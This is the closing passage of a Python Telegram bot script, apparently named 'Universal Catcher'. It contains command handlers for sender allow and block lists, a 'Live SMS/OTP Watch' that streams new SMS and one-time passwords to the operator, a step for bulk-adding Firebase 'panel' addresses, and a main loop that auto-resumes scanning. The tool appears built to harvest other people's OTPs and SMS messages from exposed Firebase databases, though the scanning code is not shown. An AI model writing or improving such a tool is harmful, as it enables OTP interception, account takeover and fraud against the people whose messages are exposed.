                save_settings(cfg)
                threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, f"⭐ <b>{esc(b)}</b> VIP list mein add ho gaya!", parse_mode="HTML", reply_markup=build_main_keyboard())
            return

        if low.startswith("delvip "):
            USER_INPUT_STATE.pop(m.chat.id, None)
            b = text.split(None, 1)[1].strip().upper()
            cfg = load_settings()
            vips = cfg.setdefault("vip_senders", list(DEFAULT_VIP_SENDERS))
            if b in vips:
                vips.remove(b)
                save_settings(cfg)
                threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, f"🗑️ <b>{esc(b)}</b> VIP list se hata diya.", parse_mode="HTML", reply_markup=build_main_keyboard())
            return

        if low.startswith("block "):
            USER_INPUT_STATE.pop(m.chat.id, None)
            b = text.split(None, 1)[1].strip().upper()
            cfg = load_settings()
            blks = cfg.setdefault("blocked_senders", list(DEFAULT_BLOCKED_SENDERS))
            if b and b not in blks:
                blks.append(b)
                save_settings(cfg)
                threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, f"🚫 <b>{esc(b)}</b> block ho gaya!", parse_mode="HTML", reply_markup=build_settings_keyboard())
            return

        if low.startswith("unblock "):
            USER_INPUT_STATE.pop(m.chat.id, None)
            b = text.split(None, 1)[1].strip().upper()
            cfg = load_settings()
            blks = cfg.setdefault("blocked_senders", list(DEFAULT_BLOCKED_SENDERS))
            if b in blks:
                blks.remove(b)
                save_settings(cfg)
                threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, f"✅ <b>{esc(b)}</b> unblock ho gaya!", parse_mode="HTML", reply_markup=build_settings_keyboard())
            return

        state = USER_INPUT_STATE.get(m.chat.id)
        if not state:
            return

        if state == "awaiting_watch_query":
            USER_INPUT_STATE.pop(m.chat.id, None)
            cfg = load_settings()
            if low == "clear_watch":
                cfg["watch_queries"] = []
                save_settings(cfg)
                threading.Thread(target=sync_to_cloud, daemon=True).start()
                bot.send_message(m.chat.id, "🗑️ Live SMS/OTP Watch cleared.", reply_markup=build_main_keyboard())
                return
            wq = cfg.setdefault("watch_queries", [])
            if low not in [x.lower() for x in wq]:
                wq.append(text.strip())
                save_settings(cfg)
                threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, f"📩 <b>Live Watch Active:</b> <code>{esc(text.strip())}</code>\nAb se iske saare <b>naye SMS/OTP</b> aapko milte rahenge (purane skip).", parse_mode="HTML", reply_markup=build_main_keyboard())
            return

        if state == "awaiting_block_sample":
            USER_INPUT_STATE.pop(m.chat.id, None)
            cfg = load_settings()
            sig = make_sample_signature(text)
            if len(sig) >= 5:
                bs = cfg.setdefault("block_samples", [])
                if sig not in bs:
                    bs.append(sig)
                    save_settings(cfg)
                    threading.Thread(target=sync_to_cloud, daemon=True).start()
                bot.send_message(m.chat.id, f"🚫 <b>Spam Sample Learned & Blocked:</b>\n<code>{esc(sig)}</code>", parse_mode="HTML", reply_markup=build_main_keyboard())
            else:
                bot.send_message(m.chat.id, "⚠️ Thoda lamba sample SMS paste karein.", reply_markup=build_main_keyboard())
            return

        if state == "awaiting_allow_sample":
            USER_INPUT_STATE.pop(m.chat.id, None)
            cfg = load_settings()
            sig = make_sample_signature(text)
            if len(sig) >= 5:
                als = cfg.setdefault("allow_samples", [])
                if sig not in als:
                    als.append(sig)
                    save_settings(cfg)
                    threading.Thread(target=sync_to_cloud, daemon=True).start()
                bot.send_message(m.chat.id, f"✅ <b>Reward Sample Learned & Allowed:</b>\n<code>{esc(sig)}</code>", parse_mode="HTML", reply_markup=build_main_keyboard())
            else:
                bot.send_message(m.chat.id, "⚠️ Thoda lamba sample SMS paste karein.", reply_markup=build_main_keyboard())
            return

        if state == "awaiting_vip_name":
            brand = re.sub(r"[^A-Z0-9]", "", text.upper())
            if len(brand) < 2:
                USER_INPUT_STATE.pop(m.chat.id, None)
                bot.send_message(m.chat.id, "❌ Valid brand/sender naam bhejein.", reply_markup=build_main_keyboard())
                return
            cfg = load_settings()
            vips = cfg.setdefault("vip_senders", list(DEFAULT_VIP_SENDERS))
            if brand not in vips:
                vips.append(brand)
                save_settings(cfg)
            PENDING_VIP_BRAND[m.chat.id] = brand
            USER_INPUT_STATE[m.chat.id] = "awaiting_vip_sample"
            bot.send_message(
                m.chat.id,
                f"⭐ <b>{esc(brand)}</b> VIP list mein add ho gaya!\n"
                f"📩 Ab is brand ka <b>1 sample SMS paste karein</b> (ya <code>SKIP</code> bhejein):",
                parse_mode="HTML"
            )
            return

        if state == "awaiting_vip_sample":
            USER_INPUT_STATE.pop(m.chat.id, None)
            brand = PENDING_VIP_BRAND.pop(m.chat.id, "")
            if low != "skip":
                cfg = load_settings()
                phrase = make_sample_signature(text)
                if len(phrase) >= 5:
                    pats = cfg.setdefault("allow_samples", [])
                    if phrase not in pats:
                        pats.append(phrase)
                        save_settings(cfg)
            threading.Thread(target=sync_to_cloud, daemon=True).start()
            bot.send_message(m.chat.id, f"✅ <b>{esc(brand)}</b> VIP + Sample active!", parse_mode="HTML", reply_markup=build_main_keyboard())
            return

        if state == "awaiting_fb_urls":
            USER_INPUT_STATE.pop(m.chat.id, None)
            if low == "clear_extra":
                open(EXTRA_PANELS_FILE, "w").close()
                sync_to_cloud(force_panels=True)
                bot.send_message(m.chat.id, "🗑️ Extra Firebase addresses cleared from local & cloud.", reply_markup=build_settings_keyboard())
                return
            existing = set(load_panel_urls())
            added = 0
            for tok in re.split(r"[\s,;]+", text):
                u = _normalize_fb_base_url(tok)
                if u and u not in existing:
                    append_line(EXTRA_PANELS_FILE, u)
                    existing.add(u)
                    added += 1
            STATS["total_panels"] = len(existing)
            PANEL_META.clear()
            PANEL_SCHEMA_CACHE.clear()
            ok = sync_to_cloud(force_panels=True)
            bot.send_message(m.chat.id, f"✅ <b>{added} Firebase Address Added!</b> Total: <code>{len(existing)}</code>\n☁️ Cloud: <code>{'✅ Synced' if ok else '⚠️ Local'}</code>", parse_mode="HTML", reply_markup=build_settings_keyboard())
            return

        if state == "awaiting_cloud_url":
            USER_INPUT_STATE.pop(m.chat.id, None)
            cu = _normalize_fb_base_url(text) or text.rstrip("/")
            if cu.lower().startswith("http"):
                cfg = load_settings()
                cfg["cloud_fb_url"] = cu
                save_settings(cfg)
                ok = sync_to_cloud(force_panels=True)
                bot.send_message(m.chat.id, f"☁️ <b>Cloud URL Saved!</b> Sync: <code>{'✅ OK' if ok else '⚠️ Check Rules'}</code>", parse_mode="HTML", reply_markup=build_settings_keyboard())
            return

# ==================== MAIN ENTRYPOINT ====================
def main():
    global CATCHER_RUNNING
    if not TELEGRAM_BOT_TOKEN:
        raise RuntimeError("TELEGRAM_BOT_TOKEN missing! Set env var.")

    restore_from_cloud()
    start_health_server()

    bot = telebot.TeleBot(TELEGRAM_BOT_TOKEN, threaded=True, num_threads=4)
    register_bot_handlers(bot)
    threading.Thread(target=tg_outbox_worker, args=(bot,), daemon=True).start()

    if ADMIN_CHAT_ID and load_panel_urls():
        CATCHER_RUNNING = True
        set_live_action("Auto-resumed scan...")
        ensure_scanner_worker(bot)

    print(f"[Universal Catcher Final] Live at {ist_str()} | Listening...")
    while True:
        try:
            bot.remove_webhook()
            bot.infinity_polling(timeout=30, long_polling_timeout=25, skip_pending=True)
        except Exception as e:
            print(f"[Polling Retry] {e}")
            time.sleep(5)

if __name__ == "__main__":
    main()
